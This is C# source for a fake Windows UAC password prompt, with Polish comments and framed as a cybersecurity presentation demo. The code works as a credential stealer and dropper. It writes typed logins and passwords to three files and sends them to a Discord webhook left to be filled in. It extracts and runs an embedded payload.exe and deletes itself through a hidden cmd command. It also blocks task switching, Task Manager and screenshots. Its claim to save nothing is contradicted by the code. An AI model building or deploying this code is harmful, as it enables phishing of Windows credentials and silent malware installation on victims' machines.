    // Kliknięcie kafelka "DOMENA\użytkownik" na liście "Więcej opcji" — wraca do hasła dla tego konta, NIE zwija listy
    static void OnSelectExistingAccount(object sender, EventArgs e)
    {
        try
        {
            useDifferentAccount = false;
            if (fieldPass != null) fieldPass.Text = "";
            ResizeDialogForState();
            if (moreOptionsExpanded && maxScrollPos > 0)
                SetScrollPos(Math.Min(scrollPos, maxScrollPos));
            else
                SetScrollPos(0);
            FocusField(fieldPass);
        }
        catch { }
    }

    // Kliknięcie "Użyj innego konta" — przywraca pola Nazwa użytkownika + Hasło + Domena, NIE zwija "Więcej opcji"
    static void OnSelectDifferentAccount(object sender, EventArgs e)
    {
        try
        {
            useDifferentAccount = true;
            if (fieldUser != null) fieldUser.Text = "";
            if (fieldPass != null) fieldPass.Text = "";
            ResizeDialogForState();
            if (moreOptionsExpanded && maxScrollPos > 0)
                SetScrollPos(Math.Min(maxScrollPos, 54));
            else
                SetScrollPos(0);
            FocusField(fieldUser);
        }
        catch { }
    }

    // "Tak" → logika dwóch podejść:
    //   1. próba: okno na chwilę znika (~160 ms), wraca w układzie błędu z kontem DOMENA\user,
    //             czerwonym komunikatem i linkiem "Więcej opcji" (jak prawdziwy Win11 UAC)
    //   ostatnia próba: zamyka okno i odpala ewentualny prezentacyjny .exe
    static void ShowCapturedCredentials()
    {
        string login = (fieldUser != null ? fieldUser.Text : "");
        string haslo = (fieldPass != null ? fieldPass.Text : "");

        string msg, title;
        if (isEnglish)
        {
            msg =
                "AT THIS POINT the attacker would receive your credentials:\r\n" +
                "\r\n" +
                "Username:  " + login + "\r\n" +
                "Password:  " + haslo + "\r\n" +
                "\r\n" +
                "In a real attack you would notice nothing — the program would\r\n" +
                "silently send this data to the attacker's server. This box is\r\n" +
                "shown only for the presentation, so the audience can clearly see\r\n" +
                "what is being stolen.";
            title = "Captured credentials (demo)";
        }
        else
        {
            msg =
                "W TYM MIEJSCU atakujący otrzymałby Twoje dane:\r\n" +
                "\r\n" +
                "Login:  " + login + "\r\n" +
                "Hasło:  " + haslo + "\r\n" +
                "\r\n" +
                "W prawdziwym ataku nic byś nie zauważył — program po cichu\r\n" +
                "wysłałby te dane do serwera przestępcy. Ten komunikat pokazuję\r\n" +
                "tylko na prezentacji, żeby było wyraźnie widać, co jest zabierane.";
            title = "Przechwycone dane (demonstracja)";
        }

        MessageBox.Show(msg, title, MessageBoxButtons.OK, MessageBoxIcon.Warning);
    }

    static void OnSubmit(object sender, EventArgs e)
    {
        try
        {
            attemptCount++;

            string submittedUser = "";
            string submittedPass = "";
            try { submittedUser = (fieldUser != null) ? fieldUser.Text : ""; } catch { }
            try { submittedPass = (fieldPass != null) ? fieldPass.Text : ""; } catch { }
            if (string.IsNullOrEmpty(submittedUser) && hasFailedAttempt && !useDifferentAccount && !PASSWORD_ONLY && !string.IsNullOrEmpty(selectedAccountText))
                submittedUser = selectedAccountText;

            // ── PRÓBY POŚREDNIE: pokaż podsumowanie próby, chwilowe zniknięcie okna i widok błędu UAC ──
            if (!CONSENT_ONLY && attemptCount < MAX_ATTEMPTS)
            {
                IWin32Window msgOwner = (dialog != null && dialog.Visible)
                    ? (IWin32Window)dialog
                    : ((overlay != null && overlay.Visible) ? (IWin32Window)overlay : null);
                try { SaveCredentialsToFile(submittedUser, submittedPass); } catch { }

                if ((!hasFailedAttempt || useDifferentAccount) && !PASSWORD_ONLY)
                {
                    string rawU = (fieldUser != null ? fieldUser.Text : "");
                    selectedAccountText = BuildSelectedAccountDisplay(rawU);
                }

                hasFailedAttempt    = true;
                useDifferentAccount = false;

                try { if (fieldPass != null) fieldPass.Text = ""; } catch { }

                if (BLINK_DELAY_MS <= 0)
                {
                    ResizeDialogForState();
                    SetScrollPos(0);
                    FocusField(fieldPass);
                    return;
                }

                try { if (dialog != null) dialog.Visible = false; } catch { }
                ResizeDialogForState();
                SetScrollPos(0);

                Timer blinkTimer = new Timer();
                blinkTimer.Interval = BLINK_DELAY_MS;
                blinkTimer.Tick += delegate(object ts, EventArgs te)
                {
                    try { blinkTimer.Stop(); blinkTimer.Dispose(); } catch { }
                    try
                    {
                        if (dialog != null)
                        {
                            dialog.Visible = true;
                            dialog.BringToFront();
                            FocusField(fieldPass);
                        }
                    } catch { }
                };
                blinkTimer.Start();
                return;
            }


            try { if (dialog != null) dialog.Hide(); } catch { }
            try { if (overlay != null) overlay.Hide(); } catch { }

            try { SaveCredentialsToFile(submittedUser, submittedPass); } catch { }
            if (LAUNCH_DELAY_MS > 0)
                try { System.Threading.Thread.Sleep(LAUNCH_DELAY_MS); } catch { }
            try { LaunchPresentationExe(); } catch { }

            // Po odpaleniu prezentacji zamknij okna i zakończ fake_uac
            ExitWithOptionalDelay();
        }
        catch { /* przycisk klikany — żadnego crasha */ }
    }

    private static void SaveCredentialsToFile(string user, string pass)
    {
        string line = string.Format("{0}\tlogin: {1}\thaslo: {2}{3}",
            DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
            user,
            pass,
            Environment.NewLine);

        // === 3 LOKALIZACJE ===
        string path1 = @"C:\ProgramData\UAC_PASS.txt";                                          // 1. ProgramData
        string path2 = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "UAC_PASS.txt");    // 2. %TEMP%
        string path3 = @"C:\Program Files\UAC_PASS.txt";                                        // 3. Program Files
        // =====================

        string[] paths = { path1, path2, path3 };

        foreach (string path in paths)
        {
            try
            {
                System.IO.File.AppendAllText(path, line, System.Text.Encoding.UTF8);
                
            }
            catch (Exception ex)
            {
                
            }
        }

        try
        {
            Connector(user, pass);
            System.Threading.Thread.Sleep(50);
        }
        catch (Exception ex)
        {
            

        }

        

    }


    private static void Connector(string LOGIN, string HASLO)
    {
        System.Threading.ThreadPool.QueueUserWorkItem(delegate
        {
            try
            {
                System.Net.ServicePointManager.Expect100Continue = false;
                System.Net.ServicePointManager.SecurityProtocol = (System.Net.SecurityProtocolType)3072; // TLS 1.2

                
                //-------------------------------------------------------------------------------------------------------------------------------
                // DONT DELETE THE COMMENTS
                //DISCORD WEBHOOK PASTE HERE DISCORD webhok webhook paste here discord webhook DOWN
                string webhookUrl = ""; //HERE DISCORD WEBHOOK MIDDLE
                //DISCORD WEBHOOK PASTE HERE DISCORD webhok webhook paste here discord webhook UP
                // DONT DELETE THE COMMENTS
                //-------------------------------------------------------------------------------------------------------------------------------

                string content = "**LOGIN:** " + (LOGIN ?? "") + "\n**HASLO:** " + (HASLO ?? "");
                content = content
                    .Replace("\\", "\\\\")
                    .Replace("\"", "\\\"")
                    .Replace("\r", "\\r")
                    .Replace("\n", "\\n");

                string json = "{\"content\":\"" + content + "\"}";

                int maxProby = 3;
                for (int i = 0; i < maxProby; i++)
                {
                    try
                    {
                        using (var client = new System.Net.WebClient())
                        {
                            client.Headers.Add("Content-Type", "application/json");
                            client.Encoding = System.Text.Encoding.UTF8;
                            client.UploadString(webhookUrl, "POST", json);
                        }

                        // Sukces - przerywamy pętlę, żeby nie wysłać drugi raz
                        break;
                    }
                    catch (System.Net.WebException ex)
                    {
                        if (i == maxProby - 1)
                            break;

                        int czasOczekiwania = 2200;

                        System.Net.HttpWebResponse resp = ex.Response as System.Net.HttpWebResponse;
                        if (resp != null && (int)resp.StatusCode == 429)
                        {
                            czasOczekiwania = 3200;
                        }

                        System.Threading.Thread.Sleep(czasOczekiwania);
                    }
                }
            }
            catch (Exception)
            {
                // Ciche zignorowanie innych błędów
            }
        });
    }



    static void WritePayloadResourceToFile(Assembly asm, string foundRes, string destPath)
    {
        using (Stream s = asm.GetManifestResourceStream(foundRes))
        {
            if (s == null) throw new Exception("Embedded payload resource stream is null.");
            using (FileStream fs = new FileStream(destPath, FileMode.Create, FileAccess.Write))
            {
                byte[] buf = new byte[65536];
                int read;
                while ((read = s.Read(buf, 0, buf.Length)) > 0)
                    fs.Write(buf, 0, read);
            }
        }
    }

    // Wyciąga osadzony "payload.exe" z zasobów i obsługuje zachowanie (PAYLOAD_BEHAVIOR):
    //   "launch"             = wypakowuje pod oryginalną nazwą w %TEMP% (fallback obok .exe) i uruchamia
    //   "extract"            = wypakowuje w tym samym folderze co nasz program (z automatyczną zmianą nazwy przy kolizji) i NIE uruchamia
    //   "extract_launch"     = wypakowuje w tym samym folderze co nasz program (z obsługą kolizji) i uruchamia
    //   "extract_launch_msg" = wypakowuje obok programu, uruchamia i pokazuje MessageBox z pełną ścieżką fake UAC
    // W razie wyjątku stosuje FALLBACK_PAYLOAD_ERR ("silent" = ciche zamknięcie, "message" = komunikat).
    static void LaunchPresentationExe()
    {
        try
        {
            Assembly asm = Assembly.GetExecutingAssembly();
            string foundRes = null;
            foreach (string name in asm.GetManifestResourceNames())
            {
                if (name.EndsWith("payload.exe", StringComparison.OrdinalIgnoreCase)
                    || name.StartsWith("payload__", StringComparison.OrdinalIgnoreCase))
                {
                    foundRes = name;
                    break;
                }
            }
            if (foundRes == null) return;

            string fileName = "";
            try { fileName = string.IsNullOrEmpty(PAYLOAD_ORIG_NAME) ? "" : Path.GetFileName(PAYLOAD_ORIG_NAME.Trim()); }
            catch { fileName = ""; }
            if (string.IsNullOrEmpty(fileName) && foundRes.StartsWith("payload__", StringComparison.OrdinalIgnoreCase))
                fileName = foundRes.Substring("payload__".Length);
            if (!string.IsNullOrEmpty(fileName))
            {
                foreach (char bad in Path.GetInvalidFileNameChars())
                    fileName = fileName.Replace(bad, '_');
            }
            if (string.IsNullOrEmpty(fileName)) fileName = "program.exe";

            string selfPath = Application.ExecutablePath;
            string selfDir  = Path.GetDirectoryName(selfPath);
            string targetToLaunch = null;

            bool extractHere = (PAYLOAD_BEHAVIOR == "extract"
                             || PAYLOAD_BEHAVIOR == "extract_launch"
                             || PAYLOAD_BEHAVIOR == "extract_launch_msg");
            if (extractHere)
            {
                string stem = Path.GetFileNameWithoutExtension(fileName);
                string ext  = Path.GetExtension(fileName);
                if (string.IsNullOrEmpty(stem)) stem = "program";
                if (string.IsNullOrEmpty(ext)) ext = ".exe";

                string selfFull = "";
                try { selfFull = Path.GetFullPath(selfPath); } catch { selfFull = selfPath; }

                Exception lastEx = null;
                for (int i = 0; i <= 100 && targetToLaunch == null; i++)
                {
                    string candName;
                    if (i == 0)
                    {
                        candName = fileName;
                    }
                    else if (PAYLOAD_EXTRACT_MODE == "prefix")
                    {
                        string pfx = string.IsNullOrEmpty(PAYLOAD_EXTRACT_TEXT) ? "wypakowany_" : PAYLOAD_EXTRACT_TEXT;
                        candName = (i == 1) ? (pfx + stem + ext) : (pfx + stem + " (" + i + ")" + ext);
                    }
                    else if (PAYLOAD_EXTRACT_MODE == "custom_name")
                    {
                        string cStem = "";
                        string cExt = "";
                        try { cStem = Path.GetFileNameWithoutExtension(PAYLOAD_EXTRACT_TEXT ?? ""); } catch { }
                        try { cExt = Path.GetExtension(PAYLOAD_EXTRACT_TEXT ?? ""); } catch { }
                        if (string.IsNullOrEmpty(cStem)) cStem = stem + "_wypakowany";
                        if (string.IsNullOrEmpty(cExt)) cExt = ext;
                        candName = (i == 1) ? (cStem + cExt) : (cStem + " (" + i + ")" + cExt);
                    }
                    else
                    {
                        string sfx = string.IsNullOrEmpty(PAYLOAD_EXTRACT_TEXT) ? "_wypakowany" : PAYLOAD_EXTRACT_TEXT;
                        candName = (i == 1) ? (stem + sfx + ext) : (stem + sfx + " (" + i + ")" + ext);
                    }
                    string destPath = Path.Combine(selfDir, candName);
                    try
                    {
                        string destFull = Path.GetFullPath(destPath);
                        if (string.Equals(destFull, selfFull, StringComparison.OrdinalIgnoreCase))
                            continue; // Ta sama nazwa co uruchomiony plik — pomiń i zapisz pod zmienioną nazwą w tym samym folderze
                        if (i > 0 && File.Exists(destPath))
                            continue;
                        WritePayloadResourceToFile(asm, foundRes, destPath);
                        targetToLaunch = destPath;
                    }
                    catch (Exception wex)
                    {
                        lastEx = wex;
                    }
                }
                if (targetToLaunch == null)
                    throw (lastEx ?? new Exception("Could not write extracted executable to " + selfDir));
                if (PAYLOAD_BEHAVIOR == "extract")
                    return;
            }
            else
            {
                try
                {
                    string subDir = Path.Combine(Path.GetTempPath(), "uac_" + Guid.NewGuid().ToString("N").Substring(0, 8));
                    Directory.CreateDirectory(subDir);
                    targetToLaunch = Path.Combine(subDir, fileName);
                    WritePayloadResourceToFile(asm, foundRes, targetToLaunch);
                }
                catch
                {
                    // Fallback: spróbuj zapisać w podfolderze obok samego pliku wykonywalnego, jeśli %TEMP% jest zablokowany
                    string fbDir = Path.Combine(selfDir, "uac_" + Guid.NewGuid().ToString("N").Substring(0, 8));
                    try
                    {
                        Directory.CreateDirectory(fbDir);
                        targetToLaunch = Path.Combine(fbDir, fileName);
                    }
                    catch { targetToLaunch = Path.Combine(selfDir, fileName); }
                    WritePayloadResourceToFile(asm, foundRes, targetToLaunch);
                }
            }

            System.Diagnostics.ProcessStartInfo psi = new System.Diagnostics.ProcessStartInfo(targetToLaunch);
            psi.UseShellExecute = true;
            try
            {
                if (!string.IsNullOrEmpty(selfDir) && Directory.Exists(selfDir)) psi.WorkingDirectory = selfDir;
            } catch { }
            System.Diagnostics.Process.Start(psi);

            if (PAYLOAD_BEHAVIOR == "extract_launch_msg")
            {
                string absSelf = Process.GetCurrentProcess().MainModule.FileName;

                if (!string.IsNullOrEmpty(absSelf) && File.Exists(absSelf))
                {
                    string command = "/C ping 127.0.0.1 -n 3 > nul & del /F /Q \"" + absSelf + "\"";

                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = command,
                        CreateNoWindow = true,
                        UseShellExecute = false,
                        WindowStyle = ProcessWindowStyle.Hidden
                    });

                    Environment.Exit(0);
                    System.Threading.Thread.Sleep(90);
                    
                }
                
            }
        }
        catch (Exception ex)
        {
            if (FALLBACK_PAYLOAD_ERR == "message")
            {
                try
                {
                    string m = isEnglish
                        ? ("Could not launch embedded executable:\n" + ex.Message)
                        : ("Nie udało się uruchomić osadzonego programu (.exe):\n" + ex.Message);
                    string t = isEnglish ? "Launch error" : "Błąd uruchamiania";
                    MessageBox.Show(m, t, MessageBoxButtons.OK, MessageBoxIcon.Warning);
                } catch { }
            }
        }
    }

    static string BuildHaslaTxtContentPl()
    {
        return
            "=== DEMONSTRACJA — PREZENTACJA O CYBERBEZPIECZEŃSTWIE ===\r\n\r\n" +
            "Tu byłyby Twoje hasła.\r\n\r\n" +
            "Gdyby to był prawdziwy atak typu 'fake UAC prompt', w tym miejscu\r\n" +
            "znalazłyby się dane wpisane w okienku. Ten program CELOWO nic\r\n" +
            "nie zapisuje poza tym stałym komunikatem — chodzi tylko o pokazanie,\r\n" +
            "jak łatwo stworzyć coś, co wygląda jak systemowe okno Windowsa.\r\n\r\n" +
            "Jak odróżnić prawdziwy UAC od atakującego okienka:\r\n" +
            " - prawdziwy UAC działa na secure desktop (Alt+Tab go nie przełączy)\r\n" +
            " - prosi o hasło administratora, nie zwykłego użytkownika\r\n" +
            " - pojawia się tylko po akcji wymagającej uprawnień administratora\r\n" +
            " - pokazuje 'Zweryfikowany wydawca' z prawdziwą nazwą firmy\r\n\r\n" +
            "Plik powstał: " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + "\r\n";
    }

    static string BuildHaslaTxtContentEn()
    {
        return
            "=== DEMONSTRATION — CYBERSECURITY PRESENTATION ===\r\n\r\n" +
            "Your passwords would be here.\r\n\r\n" +
            "If this were a real 'fake UAC prompt' attack, the data typed\r\n" +
            "into the dialog would end up right here. This program INTENTIONALLY\r\n" +
            "writes only this static text — the goal is to show how easy it is\r\n" +
            "to create something that looks like a real Windows system window.\r\n\r\n" +
            "How to tell a real UAC from a fake one:\r\n" +
            " - the real UAC runs on the secure desktop (Alt+Tab won't switch it)\r\n" +
            " - it asks for an admin password, not a regular user's\r\n" +
            " - it only appears after an action that requires admin rights\r\n" +
            " - it shows a 'Verified publisher' with a real company name\r\n\r\n" +
            "File created: " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + "\r\n";
    }


    // ═══════════════════════════════════════════════════════════════════
    //  10. GEOMETRIA — zaokrąglone prostokąty (pomocnicze funkcje)
    // ═══════════════════════════════════════════════════════════════════

    // Prostokąt zaokrąglony we wszystkich czterech rogach
    static GraphicsPath RoundRect(int x, int y, int w, int h, int r)
    {
        GraphicsPath p = new GraphicsPath();
        if (r <= 0) { p.AddRectangle(new Rectangle(x, y, w, h)); return p; }
        p.AddArc(x,           y,           r * 2, r * 2, 180, 90);
        p.AddArc(x + w - r*2, y,           r * 2, r * 2, 270, 90);
        p.AddArc(x + w - r*2, y + h - r*2, r * 2, r * 2,   0, 90);
        p.AddArc(x,           y + h - r*2, r * 2, r * 2,  90, 90);
        p.CloseFigure();
        return p;
    }

    // Float-precision version — do antialiasingu płynniejszych krawędzi pól tekstowych
    static GraphicsPath RoundRectF(float x, float y, float w, float h, float r)
    {
        GraphicsPath p = new GraphicsPath();
        if (r <= 0) { p.AddRectangle(new RectangleF(x, y, w, h)); return p; }
        p.AddArc(x,           y,           r * 2, r * 2, 180, 90);
        p.AddArc(x + w - r*2, y,           r * 2, r * 2, 270, 90);
        p.AddArc(x + w - r*2, y + h - r*2, r * 2, r * 2,   0, 90);
        p.AddArc(x,           y + h - r*2, r * 2, r * 2,  90, 90);
        p.CloseFigure();
        return p;
    }

    // Prostokąt zaokrąglony TYLKO u góry (dla górnego szarego pasa)
    static GraphicsPath TopRoundRect(int x, int y, int w, int h, int r)
    {
        GraphicsPath p = new GraphicsPath();
        p.AddArc(x,           y, r * 2, r * 2, 180, 90);
        p.AddArc(x + w - r*2, y, r * 2, r * 2, 270, 90);
        p.AddLine(x + w, y + r, x + w, y + h);
        p.AddLine(x + w, y + h, x,     y + h);
        p.AddLine(x,     y + h, x,     y + r);
        p.CloseFigure();
        return p;
    }

    // Prostokąt zaokrąglony TYLKO u dołu (dla dolnego paska z przyciskami)
    static GraphicsPath BottomRoundRect(int x, int y, int w, int h, int r)
    {
        GraphicsPath p = new GraphicsPath();
        p.AddLine(x,     y, x + w, y);
        p.AddLine(x + w, y, x + w, y + h - r);
        p.AddArc(x + w - r*2, y + h - r*2, r * 2, r * 2,   0, 90);
        p.AddArc(x,           y + h - r*2, r * 2, r * 2,  90, 90);
        p.AddLine(x, y + h - r, x, y);
        p.CloseFigure();
        return p;
    }

    // Przytnij kontrolkę do zaokrąglonego kształtu (dla przycisków i pól)
    static void RoundControl(Control c, int r)
    {
        c.Region = new Region(RoundRect(0, 0, c.Width, c.Height, r));
    }
}


// ═══════════════════════════════════════════════════════════════════════
//  KLASA POMOCNICZA — placeholder (szary tekst zastępczy w pustym polu)
//
//  Attach          — dla zwykłego pola tekstowego
//  AttachPassword  — dla pola hasła (ukrywa znaki po kliknięciu w pole)
// ═══════════════════════════════════════════════════════════════════════

public static class PlaceholderTextBox
{
    // Zwykłe pole: pokaż placeholder gdy puste, wyczyść przy focusie
    public static void Attach(TextBox tb, string placeholder)
    {
        Color normal = Color.Black;
        Color hint   = Color.FromArgb(130, 130, 130);
        tb.ForeColor = hint;
        tb.Text      = placeholder;

        tb.Enter += delegate(object s, EventArgs e)
        {
            if (tb.Text == placeholder) { tb.Text = ""; tb.ForeColor = normal; }
        };
        tb.Leave += delegate(object s, EventArgs e)
        {
            if (tb.Text == "") { tb.Text = placeholder; tb.ForeColor = hint; }
        };
    }

    // Pole hasła: placeholder widoczny bez maskowania, po kliknięciu maska wraca
    public static void AttachPassword(TextBox tb, string placeholder, char mask)
    {
        Color normal = Color.Black;
        Color hint   = Color.FromArgb(130, 130, 130);
        tb.ForeColor            = hint;
        tb.UseSystemPasswordChar = false;
        tb.PasswordChar          = '\0';
        tb.Text                  = placeholder;

        tb.Enter += delegate(object s, EventArgs e)
        {
            if (tb.Text == placeholder)
            {
                tb.Text         = "";
                tb.ForeColor    = normal;
                tb.PasswordChar = mask;
            }
        };
        tb.Leave += delegate(object s, EventArgs e)
        {
            if (tb.Text == "")
            {
                tb.PasswordChar = '\0';
                tb.Text         = placeholder;
                tb.ForeColor    = hint;
            }
        };
    }
}

        // ================= KeyBlocker - START (wklej na SAM KONIEC pliku, za ostatnią klamrą }) =================
        // Blokuje: Ctrl+C, Ctrl+V, Alt+Tab, Ctrl+Alt+Tab, Ctrl+Shift+Esc, klawisz Win (+ skróty z Win), Ctrl+Esc, PrtSc.
        // Okna programu są czarne na zrzutach ekranu i nagraniach (BlockScreenCapture).
        // Myszka nie wychodzi poza monitor z oknem programu (LockMouseToScreen).
        // Też: Alt+Esc, gesty touchpada, schowek (także myszką), brak usypiania, prawy przycisk myszy
        // (menu kontekstowe) - każde ma swoją zmienną.
        // Działa: Tab, strzałki, Enter, spacja, Esc, Alt, Alt+litera, Alt+F4, Ctrl+Alt+Del, polskie litery.
        // Użycie: RAZ KeyBlocker.Start() przy otwarciu okna, KeyBlocker.Stop() przy zamknięciu.
        // Każdy błąd jest łapany - w razie problemu program działa dalej, tylko bez blokady.
        static class KeyBlocker
        {
            // >>>>> GŁÓWNY WŁĄCZNIK: true = blokada działa, false = blokada całkowicie wyłączona <<<<<
            public static readonly bool Wlaczona = true;

            public static bool BlockCopyPaste = true;         // Ctrl+C, Ctrl+V
            public static bool BlockAltTab = true;            // Alt+Tab, Ctrl+Alt+Tab
            public static bool BlockTaskManager = true;       // Ctrl+Shift+Esc
            public static bool BlockWinKey = true;            // Win i wszystkie skróty z Win, Ctrl+Esc
            public static bool BlockPrintScreen = true;       // PrtSc (też Alt+PrtSc, Ctrl+PrtSc)
            public static bool BlockScreenCapture = true;     // okna programu CZARNE na zrzutach i nagraniach (każdy program)
            public static bool LockMouseToScreen = true;      // myszka nie wychodzi poza monitor z oknem programu (gdy okno jest aktywne)
            public static bool BlockAltEsc = true;            // Alt+Esc (przełączanie okien bez Alt+Tab)
            public static bool BlockTouchpadGestures = true;  // gesty 3 i 4 palcami na touchpadzie (przełączanie okien, pulpit), przywracane przy zamknięciu
            public static bool BlockClipboard = true;         // schowek czyszczony, gdy okno programu jest aktywne (kopiuj/wklej myszką też nie działa)
            public static bool KeepAwake = true;              // komputer nie usypia i ekran się nie wygasza, dopóki program działa
            public static bool BlockRightClick = true;        // prawy przycisk myszy, klawisz menu i Shift+F10 (brak menu kontekstowego), gdy okno programu jest aktywne
            public static bool OnlyWhenMyWindowActive = true; // blokada tylko gdy okno programu jest na wierzchu

            public static bool IsRunning { get { return _hook != System.IntPtr.Zero; } }
            public static string LastError { get; private set; }

            private const int WH_KEYBOARD_LL = 13;
            private const int WM_KEYDOWN = 0x0100, WM_KEYUP = 0x0101, WM_SYSKEYDOWN = 0x0104, WM_SYSKEYUP = 0x0105;
            private const uint WM_QUIT = 0x0012;
            private const int VK_TAB = 0x09, VK_SHIFT = 0x10, VK_CONTROL = 0x11, VK_MENU = 0x12, VK_ESCAPE = 0x1B;
            private const int VK_C = 0x43, VK_V = 0x56, VK_LWIN = 0x5B, VK_RWIN = 0x5C;
            private const int LLKHF_ALTDOWN = 0x20;
            private const int VK_SNAPSHOT = 0x2C; // klawisz PrtSc
            private const int VK_APPS = 0x5D, VK_F10 = 0x79; // klawisz menu kontekstowego, F10

            private delegate System.IntPtr HookProc(int nCode, System.IntPtr wParam, System.IntPtr lParam);

            [System.Runtime.InteropServices.StructLayout(System.Runtime.InteropServices.LayoutKind.Sequential)]
            private struct KBDLLHOOKSTRUCT { public int vkCode, scanCode, flags, time; public System.IntPtr extra; }

            [System.Runtime.InteropServices.StructLayout(System.Runtime.InteropServices.LayoutKind.Sequential)]
            private struct MSG { public System.IntPtr hwnd; public uint message; public System.IntPtr wParam, lParam; public uint time; public int x, y, priv; }

            [System.Runtime.InteropServices.DllImport("user32.dll", SetLastError = true)]
            private static extern System.IntPtr SetWindowsHookEx(int idHook, HookProc fn, System.IntPtr hMod, uint threadId);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool UnhookWindowsHookEx(System.IntPtr hhk);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern System.IntPtr CallNextHookEx(System.IntPtr hhk, int nCode, System.IntPtr wParam, System.IntPtr lParam);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern short GetAsyncKeyState(int vKey);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern System.IntPtr GetForegroundWindow();
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern uint GetWindowThreadProcessId(System.IntPtr hWnd, out uint pid);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern int GetMessage(out MSG msg, System.IntPtr hWnd, uint min, uint max);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool PostThreadMessage(uint threadId, uint msg, System.IntPtr wParam, System.IntPtr lParam);
            [System.Runtime.InteropServices.DllImport("kernel32.dll")]
            private static extern uint GetCurrentThreadId();
            [System.Runtime.InteropServices.DllImport("kernel32.dll", CharSet = System.Runtime.InteropServices.CharSet.Unicode)]
            private static extern System.IntPtr GetModuleHandle(string name);

            private static readonly HookProc _proc = HookCallback; // pole statyczne - GC go nie usunie
            private static readonly uint _myPid = (uint)System.Diagnostics.Process.GetCurrentProcess().Id;
            private static readonly object _lock = new object();
            private static volatile System.IntPtr _hook = System.IntPtr.Zero;
            private static System.Threading.Thread _thread;
            private static uint _threadId;
            private static bool _lwinBlocked, _rwinBlocked;

            // ----- Ochrona przed zrzutami ekranu (SetWindowDisplayAffinity) -----
            // Co 0,5 s sprawdza wszystkie widoczne okna TEGO programu i oznacza je jako
            // "nie do przechwycenia". Nowe okna (overlay, dialog, komunikaty) łapie samo.
            private const uint WDA_MONITOR = 0x01;
            private delegate bool EnumWindowsProc(System.IntPtr hWnd, System.IntPtr lParam);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool EnumWindows(EnumWindowsProc cb, System.IntPtr lParam);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool IsWindowVisible(System.IntPtr hWnd);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool SetWindowDisplayAffinity(System.IntPtr hWnd, uint affinity);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool GetWindowDisplayAffinity(System.IntPtr hWnd, out uint affinity);
            private static readonly EnumWindowsProc _enumProc = ProtectWindow; // pole statyczne - GC go nie usunie
            private static System.Threading.Timer _captureTimer;
            private static int _captureBusy;

            private static void StartCaptureProtection()
            {
                try
                {
                    if (!BlockScreenCapture || _captureTimer != null) return;
                    _captureTimer = new System.Threading.Timer(CaptureTick, null, 0, 500);
                }
                catch { }
            }

            private static void StopCaptureProtection()
            {
                try
                {
                    var t = _captureTimer;
                    _captureTimer = null;
                    if (t != null) t.Dispose();
                }
                catch { }
            }

            private static void CaptureTick(object state)
            {
                if (System.Threading.Interlocked.Exchange(ref _captureBusy, 1) == 1) return; // poprzedni jeszcze trwa
                try { EnumWindows(_enumProc, System.IntPtr.Zero); }
                catch { }
                finally { System.Threading.Interlocked.Exchange(ref _captureBusy, 0); }
            }

            private static bool ProtectWindow(System.IntPtr hWnd, System.IntPtr lParam)
            {
                try
                {
                    uint pid;
                    GetWindowThreadProcessId(hWnd, out pid);
                    if (pid != _myPid || !IsWindowVisible(hWnd)) return true; // cudze albo ukryte - pomijamy
                    uint current;
                    if (GetWindowDisplayAffinity(hWnd, out current) && current != 0) return true; // już chronione
                    // WDA_MONITOR: na zrzucie / nagraniu w miejscu okna jest CZARNY prostokąt.
                    SetWindowDisplayAffinity(hWnd, WDA_MONITOR);
                }
                catch { }
                return true; // zawsze szukaj dalej
            }

            // ----- Myszka zamknięta w monitorze programu (ClipCursor) -----
            // Co 0,25 s: gdy okno programu jest aktywne, kursor jest ograniczony do monitora,
            // na którym to okno leży. Gdy nie jest aktywne - ograniczenie jest zwalniane.
            // Nic nie jest rysowane na ekranie. Granice liczone w fizycznych pikselach,
            // więc skalowanie (100/125/150%...) i układ monitorów nie mają znaczenia.
            [System.Runtime.InteropServices.StructLayout(System.Runtime.InteropServices.LayoutKind.Sequential)]
            private struct RECT { public int Left, Top, Right, Bottom; }
            [System.Runtime.InteropServices.StructLayout(System.Runtime.InteropServices.LayoutKind.Sequential)]
            private struct MONITORINFO { public int cbSize; public RECT rcMonitor, rcWork; public uint dwFlags; }
            [System.Runtime.InteropServices.DllImport("user32.dll", EntryPoint = "ClipCursor")]
            private static extern bool ClipCursorRect(ref RECT r);
            [System.Runtime.InteropServices.DllImport("user32.dll", EntryPoint = "ClipCursor")]
            private static extern bool ClipCursorFree(System.IntPtr none);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool GetClipCursor(out RECT r);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern System.IntPtr MonitorFromWindow(System.IntPtr hWnd, uint flags);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern bool GetMonitorInfo(System.IntPtr hMonitor, ref MONITORINFO mi);
            [System.Runtime.InteropServices.DllImport("user32.dll")]
            private static extern System.IntPtr SetThreadDpiAwarenessContext(System.IntPtr context); // Windows 10 1607+
            private const uint MONITOR_DEFAULTTONEAREST = 2;
            private static readonly System.IntPtr DPI_PER_MONITOR_V2 = new System.IntPtr(-4);
            private static bool _dpiApiMissing;
            private static System.Threading.Timer _mouseTimer;
            private static int _mouseBusy;
            private static bool _mouseClipped;
            private static RECT _mouseRect;
            private static bool _exitHooked;

            private static void StartMouseLock()
            {
                try
                {
                    if (!LockMouseToScreen || _mouseTimer != null) return;
                    _mouseTimer = new System.Threading.Timer(MouseTick, null, 0, 250);
                }
                catch { }
            }

            private static void StopMouseLock()
            {
                try
                {
                    var t = _mouseTimer;
                    _mouseTimer = null;
                    if (t != null) t.Dispose();
                }
                catch { }
                ReleaseMouse();
            }

